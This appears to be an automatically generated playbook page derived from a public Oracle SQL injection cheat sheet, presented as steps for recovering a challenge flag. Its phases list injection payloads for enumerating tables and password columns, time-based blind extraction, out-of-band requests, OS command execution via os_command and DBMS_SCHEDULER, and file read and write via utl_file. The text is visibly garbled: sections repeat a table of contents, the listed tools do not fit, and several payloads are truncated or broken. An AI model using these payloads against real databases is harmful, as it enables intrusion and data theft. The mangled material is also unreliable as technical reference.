# Oracle SQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E00F1E6315AFB8C4`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/OracleSQL Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/OracleSQL%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Oracle SQL Default Databases Oracle SQL Comments Oracle SQL Enumeration Oracle SQL Database Credentials Oracle SQL Methodology Oracle SQL List Databases Oracle SQL List Tables Oracle SQL List Columns Oracle SQL Error Based Oracle SQL Blind Oracle Blind With Substring Equivalent Oracle SQL Time Based Oracle SQL Out of Band Oracle SQL Command Execution Oracle Java Execution Oracle Java Class OracleSQL File Manipulation OracleSQL Read File OracleSQL Write File Package os_command DBMS_SCHEDULER Jobs References

## Concept

Oracle SQL Default Databases Oracle SQL Comments Oracle SQL Enumeration Oracle SQL Database Credentials Oracle SQL Methodology Oracle SQL List Databases Oracle SQL List Tables Oracle SQL List Columns Oracle SQL Error Based Oracle SQL Blind Oracle Blind With Substring Equivalent Oracle SQL Time Based Oracle SQL Out of Band Oracle SQL Command Execution Oracle Java Execution Oracle Java Class OracleSQL File Manipulation OracleSQL Read File OracleSQL Write File Package os_command DBMS_SCHEDULER Jobs References

## Objective

Reproduce the documented solution for Oracle SQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Oracle SQL List Databases
- Oracle SQL List Tables
- Oracle SQL List Columns
- Oracle SQL Time Based

## Tools

burpsuite, file, radare2

## Phases

### analysis: Oracle SQL List Databases

Perform the documented Oracle SQL List Databases step.

Documented artifact:
SELECT DISTINCT owner FROM all_tables;
SELECT OWNER FROM (SELECT DISTINCT(OWNER) FROM SYS.ALL_TABLES)

### analysis: Oracle SQL List Tables

Perform the documented Oracle SQL List Tables step.

Documented artifact:
SELECT table_name FROM all_tables;
SELECT owner, table_name FROM all_tables;
SELECT owner, table_name FROM all_tab_columns WHERE column_name LIKE '%PASS%';
SELECT OWNER,TABLE_NAME FROM SYS.ALL_TABLES WHERE OWNER=''

### analysis: Oracle SQL List Columns

Perform the documented Oracle SQL List Columns step.

Documented artifact:
SELECT column_name FROM all_tab_columns WHERE table_name = 'blah';
SELECT COLUMN_NAME,DATA_TYPE FROM SYS.ALL_TAB_COLUMNS WHERE TABLE_NAME='' AND OWNER=''

### analysis: Oracle SQL Time Based

Perform the documented Oracle SQL Time Based step.

Documented artifact:
AND [RANDNUM]=DBMS_PIPE.RECEIVE_MESSAGE('[RANDSTR]',[SLEEPTIME]) 
AND 1337=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('RANDSTR',10) ELSE 1337 END)

### analysis: Oracle SQL Out of Band

Perform the documented Oracle SQL Out of Band step.

Documented artifact:
SELECT EXTRACTVALUE(xmltype(' %remote;]>'),'/l') FROM dual

### analysis: Package os_command

Perform the documented Package os_command step.

Documented artifact:
SELECT os_command.exec_clob('') cmd from dual

### analysis: DBMS_SCHEDULER Jobs

Perform the documented DBMS_SCHEDULER Jobs step.

Documented artifact:
DBMS_SCHEDULER.CREATE_JOB (job_name => 'exec', job_type => 'EXECUTABLE', job_action => '', enabled => TRUE)

### analysis: OracleSQL Read File

Perform the documented OracleSQL Read File step.

Documented artifact:
utl_file.get_line(utl_file.fopen('/path/to/','file','R'), )

### analysis: OracleSQL Write File

Perform the documented OracleSQL Write File step.

Documented artifact:
utl_file.put_line(utl_file.fopen('/path/to/','file','R'), )

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/OracleSQL Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/OracleSQL%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
